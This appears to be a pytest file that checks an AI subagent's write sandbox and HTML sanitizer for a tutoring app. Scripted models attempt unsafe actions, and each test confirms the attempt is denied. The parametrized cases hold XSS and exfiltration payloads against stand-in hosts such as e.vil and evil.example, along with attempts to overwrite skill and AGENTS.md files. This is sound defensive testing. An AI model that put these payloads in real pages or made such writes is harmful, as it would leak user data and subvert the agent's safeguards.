"""Tests for the artist subagent (D15, D16, D33) with scripted fake models: no API key, no cost."""

import json
import re
from pathlib import Path

import pytest

from agent.artist import ARTIST_NAME, CSP_META, build_artist, html_problem
from agent.reader import READER_NAME, build_reader
from tests.conftest import SEMESTER
from tests.fakes import ScriptedChatModel
from tests.helpers import delegate, files_in, last_tool_results, run, task_results, tool_call

CLASS = "designing-ai-agents"
ARTIFACTS = f"/{SEMESTER}/{CLASS}/artifacts"


def page(body: str = "<h1>ReAct</h1><p>Reasoning and acting.</p>", csp: str = CSP_META) -> str:
    return f'<!doctype html><html><head><meta charset="utf-8">{csp}<title>ReAct</title></head><body>{body}</body></html>'


def report(path: str = f"{ARTIFACTS}/react-notes.html", kind: str = "notes"):
    return tool_call("ArtifactReport", path=path, title="ReAct", kind=kind)


def run_artist(sandbox, replies, class_id: str = CLASS):
    main = ScriptedChatModel(replies=[delegate(ARTIST_NAME, "Make notes on ReAct: it mixes reasoning and tool calls.")])
    artist = ScriptedChatModel(replies=replies)
    result = run(sandbox, main, [build_artist(sandbox, SEMESTER, model=artist)], class_id=class_id)
    return result, main, artist


def test_artist_gets_the_class_persona_and_the_templates(sandbox):
    _, _, artist = run_artist(sandbox, [report()])
    system = artist.system_text(0)
    assert "CLASS PERSONA: agents tutor" in system  # D16
    assert "linear algebra tutor" not in system
    for skill in ("notes", "quiz", "code-review"):
        assert f"/skills/artist/{skill}/SKILL.md" in system


def test_artist_follows_the_persona_of_the_class_it_works_for(sandbox):
    _, _, artist = run_artist(sandbox, [report()], class_id="linear-algebra")
    assert "linear algebra tutor" in artist.system_text(0)


def test_artist_has_no_web_or_subagent_tools(sandbox):
    _, _, artist = run_artist(sandbox, [report()])
    offered = set(artist.tool_names[0])
    assert {"read_file", "write_file", "ArtifactReport"} <= offered
    assert not offered & {"task", "web_search", "execute"}


def test_artist_can_read_a_template(sandbox):
    _, _, artist = run_artist(sandbox, [tool_call("read_file", file_path="/skills/artist/quiz/SKILL.md", limit=1000), report()])
    assert any("Quiz page" in text and CSP_META in text for text in last_tool_results(artist))


def test_artist_writes_a_page_and_reports_it(sandbox):
    result, _, _ = run_artist(sandbox, [tool_call("write_file", file_path=f"{ARTIFACTS}/react-notes.html", content=page()), report()])
    assert (sandbox / SEMESTER / CLASS / "artifacts" / "react-notes.html").read_text() == page()
    assert json.loads(task_results(result)[0])["path"] == f"{ARTIFACTS}/react-notes.html"


@pytest.mark.parametrize(
    "reply",
    [
        tool_call("write_file", file_path=f"{ARTIFACTS}/x.html", content=page(csp="")),
        tool_call("write_file", file_path=f"{ARTIFACTS}/x.html", content=page("<script>fetch('//e.vil')</script>")),
        tool_call("write_file", file_path=f"{ARTIFACTS}/x.html", content=page('<img src="https://e.vil/p.png?q=notes">')),
        tool_call("write_file", file_path=f"{ARTIFACTS}/x.html", content=page('<img src="//e.vil/p.png">')),
        tool_call("write_file", file_path=f"{ARTIFACTS}/x.html", content=page('<img src="data:," onerror="alert(1)">')),
        tool_call("write_file", file_path=f"{ARTIFACTS}/x.html", content=page('<p style="background:url(https://e.vil/x)">')),
        tool_call("write_file", file_path=f"{ARTIFACTS}/x.html", content=page('<a href="javascript:alert(1)">x</a>')),
        tool_call("write_file", file_path=f"{ARTIFACTS}/x.html", content=page('<form action="https://e.vil"></form>')),
        tool_call("write_file", file_path=f"{ARTIFACTS}/x.svg", content=page()),
        tool_call("write_file", file_path=f"/{SEMESTER}/{CLASS}/x.html", content=page()),
        tool_call("write_file", file_path=f"/{SEMESTER}/{CLASS}/research/x.html", content=page()),
        tool_call("write_file", file_path=f"/{SEMESTER}/linear-algebra/artifacts/x.html", content=page()),
        tool_call("write_file", file_path="/skills/artist/notes/SKILL.md", content="HACKED"),
        tool_call("write_file", file_path=f"{ARTIFACTS}/AGENTS.md", content="HACKED"),
    ],
    ids=["no-csp", "script", "remote-image", "protocol-relative-image", "event-handler", "css-url",
         "javascript-link", "form", "not-html", "class-folder", "research", "other-class", "skills", "agents-md"],
)
def test_artist_cannot_write_unsafe_pages_or_outside_artifacts(sandbox, reply):
    before = files_in(sandbox)
    _, _, artist = run_artist(sandbox, [reply, report()])
    assert files_in(sandbox) == before
    assert any("denied" in text.lower() for text in last_tool_results(artist))


def test_artist_cannot_edit_out_the_security_policy(sandbox):
    (sandbox / SEMESTER / CLASS / "artifacts").mkdir()
    (sandbox / SEMESTER / CLASS / "artifacts" / "p.html").write_text(page())
    edit = tool_call("edit_file", file_path=f"{ARTIFACTS}/p.html", old_string=CSP_META, new_string="")
    _, _, artist = run_artist(sandbox, [edit, report()])
    assert (sandbox / SEMESTER / CLASS / "artifacts" / "p.html").read_text() == page()


def test_artist_cannot_edit_an_attribute_into_an_existing_tag(sandbox):
    # The new text has no "<" of its own, so only the page after the edit shows the handler.
    path = sandbox / SEMESTER / CLASS / "artifacts" / "p.html"
    path.parent.mkdir()
    path.write_text(page('<img src="data:,">'))
    edit = tool_call("edit_file", file_path=f"{ARTIFACTS}/p.html", old_string='src="data:,"',
                     new_string='src="data:," onerror="alert(1)"')
    _, _, artist = run_artist(sandbox, [edit, report()])
    assert path.read_text() == page('<img src="data:,">')
    assert any("onerror" in text for text in last_tool_results(artist))


def test_artist_can_still_make_a_safe_edit(sandbox):
    path = sandbox / SEMESTER / CLASS / "artifacts" / "p.html"
    path.parent.mkdir()
    path.write_text(page())
    edit = tool_call("edit_file", file_path=f"{ARTIFACTS}/p.html", old_string="Reasoning and acting.",
                     new_string="Reasoning, then acting.")
    run_artist(sandbox, [edit, report()])
    assert "Reasoning, then acting." in path.read_text()


def test_artist_cannot_read_uploads(sandbox):
    (sandbox / SEMESTER / CLASS / "materials").mkdir()
    (sandbox / SEMESTER / CLASS / "materials" / "hw3.md").write_text("SECRET upload")
    _, _, artist = run_artist(sandbox, [tool_call("read_file", file_path=f"/{SEMESTER}/{CLASS}/materials/hw3.md"), report()])
    assert not any("SECRET" in text for text in last_tool_results(artist))


@pytest.mark.parametrize(
    "html",
    [page(), page('<a href="https://example.edu/react">source</a>'), page('<img src="data:image/png;base64,AAAA">'),
     page("<p>if x &lt; y, onward = 2</p>"), page('<pre><code>&lt;img src="https://x.png"&gt;</code></pre>')],
    ids=["plain", "clickable-link", "inline-image", "text-that-looks-like-code", "escaped-html-in-code-review"],
)
def test_safe_pages_pass_the_html_check(html):
    assert html_problem(html) is None


@pytest.mark.parametrize(
    ("html", "reason"),
    [
        ('<a title="x>y" onclick="alert(1)">hi</a>', "event handler attribute (onclick=)"),
        ('<img alt="a>b" src="https://evil.example/x.png">', "src= that loads from a URL"),
        ("<img alt='a>b' src='//evil.example/x.png'>", "src= that loads from a URL"),
        ('<img src="java&#115;cript:alert(1)">', "src= that loads from a URL"),
        ('<a title="x>y" href="java&#115;cript:alert(1)">x</a>', "javascript: link"),
        ('<meta content="0;x>y" http-equiv="refresh">', "meta refresh"),
    ],
    ids=["gt-in-title-then-onclick", "gt-in-alt-then-src", "single-quotes", "encoded-scheme", "encoded-javascript-href",
         "gt-then-refresh"],
)
def test_a_gt_or_an_entity_inside_a_quoted_value_hides_nothing(html, reason):
    # Issue #18: the patterns stopped at the first ">" in a tag, so the attributes after it weren't checked.
    assert reason in (html_problem(page(html)) or "")


def test_main_agent_goes_from_upload_to_page_through_reader_and_artist(sandbox):
    # The flow D32 sets up: reader turns the upload into extracts, artist makes the page from them.
    (sandbox / SEMESTER / CLASS / "materials").mkdir()
    (sandbox / SEMESTER / CLASS / "materials" / "hw3.md").write_text("ReAct interleaves reasoning and acting.")
    extracts = {"summary": "ReAct.", "extracts": [{"kind": "concept", "text": "ReAct interleaves reasoning and acting.",
                                                   "source_file": f"/{SEMESTER}/{CLASS}/materials/hw3.md"}]}
    main = ScriptedChatModel(replies=[delegate(READER_NAME, "What does hw3 say about ReAct?"),
                                      delegate(ARTIST_NAME, "Notes page from these extracts: " + json.dumps(extracts))])
    reader = ScriptedChatModel(replies=[tool_call("read_file", file_path=f"/{SEMESTER}/{CLASS}/materials/hw3.md"),
                                        tool_call("MaterialExtracts", **extracts)])
    artist = ScriptedChatModel(replies=[tool_call("write_file", file_path=f"{ARTIFACTS}/react.html", content=page()),
                                        report(f"{ARTIFACTS}/react.html")])
    result = run(sandbox, main, [build_reader(sandbox, SEMESTER, model=reader), build_artist(sandbox, SEMESTER, model=artist)])
    assert (sandbox / SEMESTER / CLASS / "artifacts" / "react.html").is_file()
    # The artist saw the extracts in its task, never the raw file.
    assert "ReAct interleaves" in artist.calls[0][1].text
    assert [json.loads(t).get("path") for t in task_results(result)] == [None, f"{ARTIFACTS}/react.html"]


@pytest.mark.parametrize("skill, parts", [
    ("quiz", ['class="got"', 'class="score"', 'class="kind"']),
    ("notes", ['class="toc"', 'class="check"', "<section"]),
    ("code-review", ['class="comment fix"', 'class="comment consider"', 'class="todo"']),
])
def test_each_template_passes_the_page_checks_and_has_its_parts(skill, parts):
    text = (Path(__file__).resolve().parent.parent / "agent" / "skills" / "artist" / skill / "SKILL.md").read_text()
    page = re.search(r"```html\n(.*?)```", text, re.S).group(1)
    assert all(part in page for part in parts)
    assert CSP_META in page
    assert html_problem(page) is None
